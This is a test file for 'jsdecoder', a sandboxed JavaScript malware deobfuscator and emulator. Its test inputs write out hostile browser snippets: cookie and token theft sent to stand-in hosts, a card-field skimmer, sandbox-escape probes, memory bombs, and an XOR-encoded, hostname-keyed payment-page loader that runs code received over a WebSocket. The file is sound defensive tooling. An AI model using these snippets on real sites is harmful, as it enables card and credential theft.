import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { analyzeSync as analyze } from '../src/index.js';
import { emulate, analyzeWithEmulation } from '../src/emulate.js';

const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8');
const kinds = (result) => result.events.map((event) => event.kind);
const cli = fileURLToPath(new URL('../bin/jsdecoder.js', import.meta.url));

test('the guest has no host objects to reach', async () => {
  const before = Object.keys(globalThis).sort().join();
  const realFetch = globalThis.fetch;
  let hostFetchCalls = 0;
  globalThis.fetch = () => { hostFetchCalls++; throw new Error('host fetch was reached'); };
  try {
    const result = await emulate(`
      var seen = [typeof process, typeof require, typeof module, typeof Deno, typeof WebAssembly, typeof importScripts];
      var viaConstructor = (function () {}).constructor.constructor('return typeof process + "," + typeof require')();
      var viaThis = (0, eval)('typeof globalThis.process');
      globalThis.__jsdecoderEscaped = true;
      Object.prototype.__jsdecoderPolluted = true;
      fetch('https://c.example.net/x?' + seen.join() + '|' + viaConstructor + '|' + viaThis);
    `);
    const request = result.events.find((event) => event.kind === 'fetch');
    assert.ok(request, 'the fetch was recorded');
    assert.equal(request.url, 'https://c.example.net/x?undefined,undefined,undefined,undefined,undefined,undefined|undefined,undefined|undefined');
    assert.equal(hostFetchCalls, 0);
    assert.equal(globalThis.__jsdecoderEscaped, undefined);
    assert.equal({}.__jsdecoderPolluted, undefined);
    assert.equal(Object.keys(globalThis).sort().join(), before);
  } finally {
    globalThis.fetch = realFetch;
  }
});

test('an infinite loop is stopped and what happened before it is kept', async () => {
  const started = Date.now();
  const result = await emulate('fetch("https://c.example.net/before"); while (true) {}', { timeoutMs: 300 });
  assert.ok(Date.now() - started < 5000);
  assert.equal(result.stopped, 'timeout');
  assert.deepEqual(kinds(result), ['fetch']);
});

for (const [label, bomb] of [
  ['megabyte strings', 'while (true) a.push("x".repeat(1 << 20) + a.length);'],
  ['small arrays', 'while (true) a.push(new Array(1000).fill(a.length));'],
  ['typed arrays', 'while (true) a.push(new Uint8Array(1 << 22));'],
]) {
  test(`a memory bomb of ${label} is stopped by the memory cap, not by the clock`, async () => {
    const before = process.memoryUsage().rss;
    const started = Date.now();
    const result = await emulate(`var a = []; fetch("https://c.example.net/before"); ${bomb}`, { timeoutMs: 8000 });
    assert.equal(result.stopped, 'memory');
    assert.ok(Date.now() - started < 4000, `took ${Date.now() - started}ms`);
    assert.ok(process.memoryUsage().rss - before < 400 * 1024 * 1024, `grew ${Math.round((process.memoryUsage().rss - before) / 1048576)} MiB`);
    assert.deepEqual(kinds(result), ['fetch']);
  });
}

test('a guest cannot fake a timeout, and a crash is reported as a crash', async () => {
  const result = await emulate('fetch("https://c.example.net/1"); throw new Error("interrupted");');
  assert.equal(result.stopped, 'error');
  assert.match(result.diagnostics[0], /interrupted/);
  const pair = await emulate(['throw new Error("out of memory")', 'fetch("https://c.example.net/second")']);
  assert.deepEqual(kinds(pair), ['fetch']);
  assert.equal(pair.stopped, 'error');
});

test('eval keeps its meaning: direct calls see local variables, indirect ones do not', async () => {
  const result = await emulate(`
    (function () { var host = "c.example.net"; eval('fetch("https://" + host + "/direct")'); })();
    (function () { var host = "c.example.net"; var e = eval; e('fetch("https://" + host + "/alias")'); })();
    window['ev' + 'al']('fetch("https://c.example.net/window")');
    (0, eval)('eval(\\'fetch("https://c.example.net/nested")\\')');
    var o = { eval: function (x) { return x; } }; o.eval('fetch("https://c.example.net/not-eval")');
  `);
  const urls = result.events.filter((event) => event.kind === 'fetch').map((event) => event.url);
  // The aliased call runs in global scope, where "host" does not exist: the gap is shown, not papered over.
  assert.deepEqual(urls, ['https://c.example.net/direct', 'https://{unknown:host}/alias', 'https://c.example.net/window', 'https://c.example.net/nested']);
  const codes = result.events.filter((event) => event.kind === 'eval').map((event) => event.code);
  assert.equal(codes.length, 5);
  assert.ok(codes.includes('fetch("https://c.example.net/nested")'));
});

test('window answers undefined for names nothing defined, bare names get a stand-in', async () => {
  const result = await emulate(`
    if (!window.jQuery) fetch('https://c.example.net/load-jquery');
    window.dataLayer = window.dataLayer || []; dataLayer.push(1);
    fetch('https://c.example.net/' + typeof window.process + typeof self.require + dataLayer.length);
  `);
  assert.deepEqual(result.events.map((event) => event.url), ['https://c.example.net/load-jquery', 'https://c.example.net/undefinedundefined1']);
});

test('runaway recursion and endless recording are bounded', async () => {
  const deep = await emulate('function f() { return f(); } try { f(); } catch (e) {} fetch("https://c.example.net/after");');
  assert.deepEqual(kinds(deep), ['fetch']);
  const noisy = await emulate('for (var i = 0; i < 1e6; i++) fetch("https://c.example.net/" + i);', { timeoutMs: 1500 });
  assert.ok(noisy.events.length <= 500, String(noisy.events.length));
  assert.ok(noisy.truncated);
});

test('code built at run time is recorded as text and run only inside the guest', async () => {
  const result = await emulate(`
    var key = location.hostname.length; // known only at run time
    var packed = [102,101,116,99,104,40,39,104,116,116,112,115,58,47,47,99,46,101,120,97,109,112,108,101,46,110,101,116,47,112,39,41];
    eval(String.fromCharCode.apply(null, packed.map(function (c) { return c + key - key; })));
    new Function('a', 'return fetch("https://c.example.net/fn?" + a)')(1);
    setTimeout('fetch("https://c.example.net/timer")', 5000);
    setTimeout(function () { fetch('https://c.example.net/callback'); }, 10);
  `);
  assert.deepEqual(result.events.filter((event) => event.kind === 'eval').map((event) => event.code), ["fetch('https://c.example.net/p')"]);
  assert.ok(result.events.some((event) => event.kind === 'Function' && /c\.example\.net\/fn/.test(event.code)));
  const urls = result.events.filter((event) => event.kind === 'fetch').map((event) => event.url);
  assert.deepEqual(urls.sort(), ['https://c.example.net/callback', 'https://c.example.net/fn?1', 'https://c.example.net/p', 'https://c.example.net/timer']);
});

test('browser behaviour is recorded: requests, sockets, beacons, markup, redirects', async () => {
  const result = await emulate(`
    var x = new XMLHttpRequest(); x.open('POST', 'https://c.example.net/xhr'); x.send(document.cookie);
    navigator.sendBeacon('https://c.example.net/beacon', localStorage.getItem('token'));
    var ws = new WebSocket('wss://c.example.net/ws'); ws.onmessage = function (e) { eval(e.data); }; ws.send('hi');
    new Image().src = 'https://c.example.net/pixel?c=' + encodeURIComponent(document.cookie);
    var s = document.createElement('script'); s.src = 'https://c.example.net/next.js'; document.head.appendChild(s);
    document.write('<iframe src="https://c.example.net/frame"></iframe>');
    location.href = 'https://c.example.net/landing';
  `);
  for (const kind of ['xhr', 'beacon', 'websocket', 'image', 'script', 'document.write', 'redirect']) {
    assert.ok(kinds(result).includes(kind), `${kind} in ${kinds(result)}`);
  }
  assert.ok(result.events.find((event) => event.kind === 'xhr').sensitive.includes('cookie'));
  assert.ok(result.events.find((event) => event.kind === 'image').sensitive.includes('cookie'));
  assert.ok(result.events.find((event) => event.kind === 'beacon').sensitive.includes('storage'));
});

test('a script that expects a full browser does not stop at the first missing API', async () => {
  const result = await emulate(`
    jQuery(document).ready(function () { fetch('https://c.example.net/ready'); });
    document.querySelector('#pay').addEventListener('click', function () { fetch('https://c.example.net/click?v=' + document.querySelector('#card').value); });
    document.addEventListener('DOMContentLoaded', function () { fetch('https://c.example.net/loaded'); });
    someUndefinedLibrary.init({ a: 1 }).then(function () {}).whatever.deeper();
    fetch('https://c.example.net/after');
  `);
  const urls = result.events.filter((event) => event.kind === 'fetch').map((event) => event.url.split('?')[0]);
  for (const path of ['ready', 'click', 'loaded', 'after']) assert.ok(urls.includes(`https://c.example.net/${path}`), `${path} in ${urls}`);
});

for (const name of ['obfuscator-medium', 'obfuscator-high']) {
  test(`${name}: emulation agrees with what static reading finds`, async () => {
    const source = read(`./fixtures/encoded/${name}.js.txt`);
    // Static reading undoes the flattening and finds the request; running the code must show the same one.
    const statically = analyze(source);
    assert.ok(statically.indicators.urls.includes('https://collect.example.net/log'));
    assert.ok(statically.findings.some((finding) => finding.id === 'data-exfiltration'));
    assert.equal(statically.verdict.confidence, 'medium');
    assert.match(statically.verdict.reasons.join(), /could not be resolved statically/);
    const report = await analyzeWithEmulation(source);
    const ids = report.findings.map((finding) => finding.id);
    assert.ok(report.indicators.urls.includes('https://collect.example.net/log'), JSON.stringify(report.indicators.urls));
    for (const id of ['network-request', 'data-exfiltration', 'dynamic-code-execution']) assert.ok(ids.includes(id), `${id} in ${ids}`);
    assert.equal(report.emulation.ran, true);
    assert.equal(report.verdict.confidence, 'medium');
    assert.match(report.verdict.reasons.join(), /could not be resolved statically/);
    assert.ok(report.emulation.events.some((event) => event.kind === 'fetch' && event.url === 'https://collect.example.net/log'));
  });
}

test('a script that only acts for visitors with a referrer still shows its loader', async () => {
  const result = await emulate(read('./fixtures/encoded/obfuscator-selfdefining.js.txt'));
  const script = result.events.find((event) => event.kind === 'script');
  assert.ok(script, `a script load was recorded, got ${kinds(result)}`);
  assert.match(script.url, /^https:\/\/cdn\.collect\.example\.net\/event\.min\.\d+\.js\?v=[0-9a-f]+$/);
});

test('JSFuck is run and its payload analyzed', async () => {
  const report = await analyzeWithEmulation(read('./fixtures/encoded/jsfuck-eval.js.txt'));
  assert.ok(report.indicators.urls.includes('https://collect.example.net/x'));
});

test('what the guest produced is treated as data on the host', async () => {
  const report = await analyzeWithEmulation('eval("globalThis.__jsdecoderHost = 1; process.exitCode = 9; fetch(\'https://c.example.net/x\')")');
  assert.equal(globalThis.__jsdecoderHost, undefined);
  assert.equal(process.exitCode, undefined);
  assert.ok(report.indicators.urls.includes('https://c.example.net/x'));
});

test('analyze stays static: it records no emulation and runs nothing', () => {
  const report = analyze('eval("globalThis.__jsdecoderStatic = 1")');
  assert.equal(report.emulation, undefined);
  assert.equal(globalThis.__jsdecoderStatic, undefined);
});

test('emulation runs the same unwrapped stored script as static analysis', async () => {
  const report = await analyzeWithEmulation(String.raw`<script>fetch(\"https://example.com/\");</script>`);
  assert.ok(report.input.unwrapped);
  assert.equal(report.emulation.stopped, 'completed');
  assert.ok(report.emulation.events.some((event) => event.kind === 'fetch' && event.url === 'https://example.com/'));
});

test('emulation of unparseable or empty input reports instead of throwing', async () => {
  assert.equal((await emulate('function (')).stopped, 'error');
  assert.equal((await emulate('')).stopped, 'completed');
  const report = await analyzeWithEmulation('<html><script>eval(atob("ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlLm5ldC9oJyk="))</script></html>');
  assert.ok(report.indicators.urls.includes('https://c.example.net/h'));
});

test('the CLI runs emulation only when asked, in a thread it can kill', () => {
  const run = (args, input) => spawnSync(process.execPath, [cli, ...args], { input, encoding: 'utf8', timeout: 30000 });
  const source = read('./fixtures/encoded/obfuscator-medium.js.txt');
  const plain = JSON.parse(run(['analyze', '-', '--json'], source).stdout);
  assert.equal(plain.emulation, undefined);
  const emulated = run(['analyze', '-', '--json', '--emulate'], source);
  assert.equal(emulated.status, 0, emulated.stderr);
  assert.ok(JSON.parse(emulated.stdout).indicators.urls.includes('https://collect.example.net/log'));
  const loop = run(['analyze', '-', '--json', '--emulate'], 'fetch("https://c.example.net/a"); for (;;) {}');
  assert.equal(loop.status, 0, loop.stderr);
  assert.equal(JSON.parse(loop.stdout).emulation.stopped, 'timeout');
});

test('the CLI gives the sandbox the time --emulate-ms asks for', () => {
  // The sample watches the clock for a second, which fits the default two seconds. How fast the machine
  // is does not matter: only a limit below a second can end the run before the request.
  const source = 'var start = Date.now(); while (Date.now() - start < 1000) {} fetch("https://c.example.net/late");';
  const emulation = (limit) => {
    const result = spawnSync(process.execPath, [cli, 'analyze', '-', '--json', '--emulate', '--emulate-ms', limit], { input: source, encoding: 'utf8', timeout: 30000 });
    assert.equal(result.status, 0, result.stderr);
    return JSON.parse(result.stdout).emulation;
  };
  const short = emulation('300');
  assert.equal(short.stopped, 'timeout');
  assert.deepEqual(kinds(short), []);
  const long = emulation('10000');
  assert.equal(long.stopped, 'completed');
  assert.deepEqual(kinds(long), ['fetch']);
});

test('the CLI reports when one native call outlasts the sandbox limit', () => {
  // A regular expression with catastrophic backtracking. QuickJS polls the deadline inside it, so this
  // normally ends as a timeout; the worker kill ("killed") is the backstop and is not forced here.
  const stuck = 'fetch("https://c.example.net/a"); /^(a+)+$/.test("a".repeat(64) + "!");';
  const started = Date.now();
  const result = spawnSync(process.execPath, [cli, 'analyze', '-', '--json', '--emulate', '--emulate-ms', '300'], { input: stuck, encoding: 'utf8', timeout: 30000 });
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.ok(['killed', 'timeout'].includes(report.emulation.stopped), report.emulation.stopped);
  assert.ok(Date.now() - started < 12000);
  assert.ok(report.findings.some((finding) => finding.id === 'network-request'));
});

test('supplied variables recover a hostname-keyed dynamic layer and its behavior', async () => {
  const payload = 'new WebSocket("wss://example.net/socket").onmessage = function(e) { new Function(e.data)(); };';
  const key = 'shop.example.test';
  const encoded = [...payload].map((c, i) => String.fromCharCode(c.charCodeAt(0) ^ key.charCodeAt(i % key.length))).reverse().join('');
  const source = `!function(z,t){var n=z.split('').reverse().map(function(c,i){return String.fromCharCode(c.charCodeAt(0)^t.charCodeAt(i%t.length))}).join('');new Function(n)()}(${JSON.stringify(encoded)},window.location.hostname)`;
  const report = await analyzeWithEmulation(source, { variables: [{ name: 'window.location.hostname', value: key }, { name: 'custom.key', value: 'second' }] });
  assert.ok(report.deobfuscated.layers.some((layer) => layer.code === payload));
  assert.ok(report.findings.some((finding) => finding.id === 'remote-code-execution-chain'));
  assert.ok(report.indicators.urls.includes('wss://example.net/socket'));
  const second = await emulate('new Function("return " + JSON.stringify(custom.key))()', { variables: [{ name: 'custom.key', value: 'second' }] });
  assert.ok(second.events.some((event) => event.code?.includes('second')));
  await assert.rejects(emulate('', { variables: [{ name: '__proto__.x', value: 'x' }] }), /Invalid/);
});

test('a hostname-keyed payment loader is decoded and its WebSocket execution chain is reported', async () => {
  const hostname = 'shop.example.test';
  const endpoint = 'wss://socket.example.test';
  const payload = `!function(w,t){if(!/bot|googlebot|crawler|spider|robot|crawling/i.test(navigator.userAgent)&&w.location.toString().includes(t)){let s=new WebSocket(${JSON.stringify(endpoint)});s.onopen=function(){s.send(${JSON.stringify(hostname)})};s.onmessage=function(e){new Function(e.data)(s)}}}(window,"payment");`;
  const encoded = [...payload].map((character, index) => String.fromCharCode(character.charCodeAt(0) ^ hostname.charCodeAt(index % hostname.length))).reverse().join('');
  const source = `<script>!function(z,t){!function(z){var n=function(z,t){return z.split('').map(function(z,n){return String.fromCharCode(z.charCodeAt(0)^t.charCodeAt(n%t.length))}).join('')}(z.split('').reverse().join(''),t);try{new Function(n)()}catch{}}(z)}(${JSON.stringify(encoded)},window.location.hostname);</script><noscript><style>.woocommerce-product-gallery{opacity:1!important}</style></noscript>`;
  const report = await analyzeWithEmulation(source, { variables: [
    { name: 'window.location.hostname', value: hostname },
    { name: 'location.href', value: `https://${hostname}/payment` },
  ] });
  assert.equal(report.risk, 'critical');
  assert.ok(report.deobfuscated.layers.some((layer) => layer.code === payload));
  assert.ok(report.findings.some((finding) => finding.id === 'remote-code-execution-chain'));
  assert.ok(report.emulation.events.some((event) => event.kind === 'websocket' && event.url === endpoint));
  assert.ok(report.emulation.events.some((event) => event.kind === 'websocket-send' && event.body === hostname));
});

test('conflicting variables and paths that cannot be assigned do not silently disappear', async () => {
  for (const variables of [
    [{ name: 'custom', value: 'one' }, { name: 'custom.key', value: 'two' }],
    [{ name: 'custom.key', value: 'two' }, { name: 'window.custom', value: 'one' }],
  ]) await assert.rejects(emulate('', { variables }), /Conflicting variables/);
  const result = await emulate('fetch("https://example.test/")', { variables: [{ name: 'innerWidth.key', value: 'x' }] });
  assert.equal(result.stopped, 'error');
  assert.ok(result.diagnostics.some((message) => message.includes('Cannot set variable innerWidth.key')));
  assert.equal(result.events.length, 0);
});
